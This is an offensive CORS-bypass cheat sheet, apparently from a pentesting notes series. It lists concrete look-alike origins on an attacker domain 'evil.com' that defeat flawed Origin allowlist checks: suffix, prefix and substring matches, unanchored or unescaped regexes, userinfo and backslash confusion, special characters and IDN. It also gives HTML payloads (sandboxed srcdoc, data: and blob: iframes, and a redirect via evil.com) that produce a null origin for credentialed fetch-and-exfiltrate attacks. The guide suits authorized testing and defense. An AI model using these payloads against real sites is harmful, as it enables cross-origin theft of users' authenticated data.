# Origin-Validation Bypass & `null`-Origin Production

When the server *tries* to validate the `Origin` against an allowlist, the bug is in
*how* it compares. This file enumerates every comparison flaw with a concrete look-alike
origin, then every way to *produce* a `null` origin. Throughout, the trusted app is
`target.com`, your wildcard-DNS host is `evil.com`. Legend: `‹…›` placeholder · `▸` ·
`⚑` gotcha · `★` high-signal.

> **Method:** register one domain with a **wildcard DNS record** (`*.evil.com` → your
> IP) so every look-alike origin below resolves to your server, then walk the list
> against the target one origin at a time (`07` has the fuzz list + script).

---

## §S — String-comparison flaws

The server does `origin.startsWith`/`endsWith`/`includes`/`== substring` instead of an
exact match. Each has a canonical bypass.

**▸ S1. `endsWith("target.com")` / suffix match ★.** Register a domain that literally
ends with the trusted string. The `.` is not required before it.
```
https://nottarget.com        https://eviltarget.com        https://xtarget.com
```
⚑ This is the single most common real-world CORS bypass (James Kettle's Bitcoin-exchange
bug was a suffix-style check).

**▸ S2. `endsWith(".target.com")` / dotted suffix.** Now you need a *real* label before
`.target.com` — so this forces you into §E chaining (subdomain takeover / XSS) *unless*
a special char lets you fake the boundary (§C below).
```
https://‹takenover›.target.com    (via subdomain takeover)   — pure-string bypass not available
```

**▸ S3. `startsWith("https://target.com")` / prefix match ★.** Put the trusted string as
the leading label(s) of your domain.
```
https://target.com.evil.com        https://target.com.evil.com:8443
```

**▸ S4. `startsWith("https://target.com")` without the dot.** If the check has no
trailing boundary, even `target.computer`-style works.
```
https://target.computer        https://target.com-evil.com        https://target.community
```

**▸ S5. `includes`/`indexOf("target.com") >= 0` / substring ★.** Trusted string anywhere
in the origin passes — combine S1 and S3 freedoms.
```
https://evil.com.target.com.evil.com      https://a-target.com-b.evil.com
```

**▸ S6. `includes("target.com")` on the path/query (origin parsed loosely).** If the
check runs on the whole URL/Referer rather than the serialized origin, hide it in the
path.
```
https://evil.com/target.com      https://evil.com/?r=https://target.com
```

---

## §R — Regex flaws

**▸ R1. Missing both anchors (`/target\.com/`) ★.** Matches the string anywhere. Prefix
*or* suffix bypass both work.
```
https://target.com.evil.com      https://eviltarget.com
```

**▸ R2. Missing start anchor (`/target\.com$/`).** Anything may precede `target.com`.
```
https://eviltarget.com      https://evil-target.com
```

**▸ R3. Missing end anchor (`/^https:\/\/target\.com/`) ★.** Anything may follow.
```
https://target.com.evil.com      https://target.com.evil.com/
```
⚑ Python's `re.match` anchors only the **start**, not the end (CVE-2026-37737,
sanic-cors). Ruby's `=~`/`match` and JS `RegExp.test` without `^…$` are unanchored both
ways. Always confirm which language/regex engine.

**▸ R4. Unescaped dot (`/api.target.com/`) ★.** `.` matches any character — register a
sibling with any char in the dot position (CVE-2026-25478, Litestar allowlist regex).
```
regex api.target.com  →  https://apiXtarget.com (register apixtarget.com)   https://api-target.com
```

**▸ R5. Dot-before-TLD unescaped (`/target\.com/` but subdomain dot literal).** Mixed
escaping: the escaped `\.com` is fine but an unescaped separator earlier lets a char
slip.
```
/(.*)\.target\.com/  without ^/$  →  https://evil.com.target.com.evil.com
```

**▸ R6. Alternation / optional group holes (`/(target|other)\.com/`).** Over-broad
alternation or an optional subdomain group `([a-z]+\.)?` that also matches your prefix.
```
https://target.com.evil.com   (the optional-subdomain group swallows your label)
```

**▸ R7. Case-insensitive host vs case-sensitive compare.** Origins are compared
case-sensitively by the server but hosts are case-insensitive to DNS; mix case to dodge
an exact-string denylist or match a loose check.
```
https://TARGET.com      https://Target.Com
```

---

## §B — Boundary & structural confusion

**▸ B1. Trailing dot (`target.com.`).** A fully-qualified name with a trailing dot is the
same host to DNS/browser but a different string to a naive allowlist — and vice-versa a
server that accepts it while the browser treats it as same-site.
```
https://target.com.        https://sub.target.com.
```

**▸ B2. Port confusion.** Allowlist compares host only, or includes an unexpected port.
```
https://target.com:1337      https://target.com:443@evil.com      https://target.com.:443
```

**▸ B3. Scheme downgrade (`http://`).** Host-only allowlist reflects the insecure scheme
→ MITM/TLS-break chain (`02` §9, `03` E4).
```
http://target.com      http://sub.target.com
```

**▸ B4. Userinfo `@` host confusion ★.** Everything before `@` is userinfo; the real host
is after it. Naive "take text up to the first `.com`" parsers trust the wrong half.
```
https://target.com@evil.com        https://evil.com\@target.com        https://target.com%40evil.com
https://user:target.com@evil.com
```

**▸ B5. Backslash / slash host confusion.** Browsers normalize `\` to `/`; a server that
splits on `/` but the browser on `\` disagree on where the host ends.
```
https://evil.com\.target.com       https://target.com\@evil.com
```

**▸ B6. Credentials/`#`/`?` smuggling before boundary.** Append a fragment/query so the
allowlist's "ends with" sees your suffix while the browser-sent origin is yours.
```
https://evil.com#.target.com       https://evil.com?.target.com     (origin still evil.com)
```

---

## §C — Browser-tolerated special characters in the host

Browsers will *send* an `Origin` whose hostname contains characters a strict allowlist
regex (usually `[a-z0-9.-]`) does not model. Register them as a **subdomain of your
wildcard-DNS domain** so `target.com‹X›.evil.com` resolves to you while a weak suffix/
substring check sees `target.com` at a boundary it didn't expect.

**▸ C1. Underscore `_` (Chrome + Firefox + Safari) ★.** The broadest — `_` is accepted in
hostnames by all three major browsers.
```
https://target.com_.evil.com        https://target.com_evil.evil.com
```

**▸ C2. Backtick `` ` `` / `%60` (Safari) ★.** The classic Corben Leo finding — Safari
sends it where Chrome/Firefox reject it.
```
https://target.com%60.evil.com
```

**▸ C3. The Danelon set `{ } | ^ ! $ & ' ( ) * + , ; ~ =` (Safari; subset elsewhere).**
Davide Danelon showed a subset of these also works beyond Safari (Firefox/Chrome/IE).
Fuzz each.
```
https://target.com%7b.evil.com ({)   https://target.com%21.evil.com (!)   https://target.com%24.evil.com ($)
https://target.com%2c.evil.com (,)   https://target.com%5e.evil.com (^)   https://target.com%7e.evil.com (~)
```

**▸ C4. Control/whitespace `%0b %0c %0d %0a %00` host split.** Vertical tab / form feed /
CR / LF / NUL can truncate or split the origin inside a buggy parser.
```
https://target.com%0b.evil.com        https://target.com%00.evil.com
```

⚑ **Delivery reality:** Chrome and Firefox validate the hostname *before* sending and
will refuse most of C2–C4, so these are frequently **Safari-only** exploits. That is
still a valid, reportable finding (Safari users are real users) — state the browser in
the report. Underscore (C1) is the one that works everywhere.

---

## §P — Punycode / IDN & IP forms

**▸ P1. IDN homograph.** Internationalized look-alike that a naive comparison treats as
trusted in one form (Unicode vs punycode).
```
https://tаrget.com  (Cyrillic а)   ↔   https://xn--trget-...   — test both representations
```

**▸ P2. IP-address equivalents.** Allowlist trusts an IP; reach it via alternate encodings
or rebinding.
```
http://127.0.0.1   http://0177.0.0.1 (octal)   http://2130706433 (decimal)   http://[::1]   http://0.0.0.0
```

---

## §N — Producing a `null` origin

When the server trusts `null` (`03` §C), manufacture it. Each is a distinct delivery
method; pick what survives the victim's browser/filters.

**▸ N1. Sandboxed iframe `srcdoc` ★.** No `allow-same-origin` ⇒ the frame's origin is
`null`. Cleanest, self-contained.
```html
<iframe sandbox="allow-scripts" srcdoc="<script>‹credentialed fetch + exfil›</script>"></iframe>
```

**▸ N2. `data:` URL document.** Documents from `data:` have origin `null`.
```html
<iframe src="data:text/html,<script>‹fetch + beacon›</script>"></iframe>
```

**▸ N3. Sandboxed iframe + `data:` child (PortSwigger lab form).**
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
 src="data:text/html,<script>‹XHR withCredentials + redirect exfil›</script>"></iframe>
```

**▸ N4. Cross-origin redirect.** A request routed through a cross-site 302 can serialize
its origin to `null`; use your own redirector or an open redirect on a third party.
```
http://evil.com/r  →  302 Location: https://api.target.com/me
```

**▸ N5. `file://` document.** A page opened from the local filesystem sends `Origin: null`
— relevant for Electron apps, exported HTML reports, and desktop clients.
```
file:///tmp/poc.html   → fetch runs as origin null
```

**▸ N6. `blob:` / reduced-privilege context.** Blob-URL documents and some reduced-
privilege frames yield `null`; fallback when `data:`/`srcdoc` is CSP-blocked.
```js
URL.createObjectURL(new Blob(['<script>…</script>'],{type:'text/html'}))
```

**▸ N7. Cross-origin `<meta http-equiv="refresh">` / sandboxed form navigation.** Script-
less navigation into a `null`-origin context when inline script is blocked upstream.
```html
<meta http-equiv="refresh" content="0;url=data:text/html,<script>…</script>">
```

---

## Picking the bypass fast

1. **See the allowlist code?** (grey-box / known library) → jump to the matching §S/§R
   entry. Libraries: sanic-cors `re.match` → R3; Litestar unescaped dot → R4; Go
   `strings.HasSuffix` → S1.
2. **Black-box?** Walk the fuzz list (`07`): junk origin → `null` → `target.com.evil.com`
   (prefix) → `eviltarget.com` (suffix) → `target.com@evil.com` → trailing dot → special
   chars. The first that comes back in ACAO is your origin.
3. **Allowlist is airtight (`.target.com` dotted suffix, anchored, escaped)?** → you need
   §E chaining (XSS on a subdomain / subdomain takeover / partner origin) or §C special
   chars on Safari. Pure string tricks won't work.

---

### Sources
- [PortSwigger — CORS (origin-parsing errors, null origin)](https://portswigger.net/web-security/cors)
- [Intigriti — Exploiting CORS misconfiguration vulnerabilities](https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-cors-misconfiguration-vulnerabilities)
- [Corben Leo / "Think Outside the Scope" — advanced CORS (special chars, Safari, ubnt.com)](https://infosecwriteups.com/think-outside-the-scope-advanced-cors-exploitation-techniques-dad019c68397)
- [bedefended — CORS security guide (Davide Danelon, special-char browser support)](https://www.bedefended.com/papers/cors-security-guide)
- [CVE-2026-37737 sanic-cors unanchored regex](https://nvd.nist.gov/vuln/detail/CVE-2026-37737) · [PentesterLab — Go CORS `HasSuffix`](https://pentesterlab.com/blog/golang-cors-vulnerabilities)
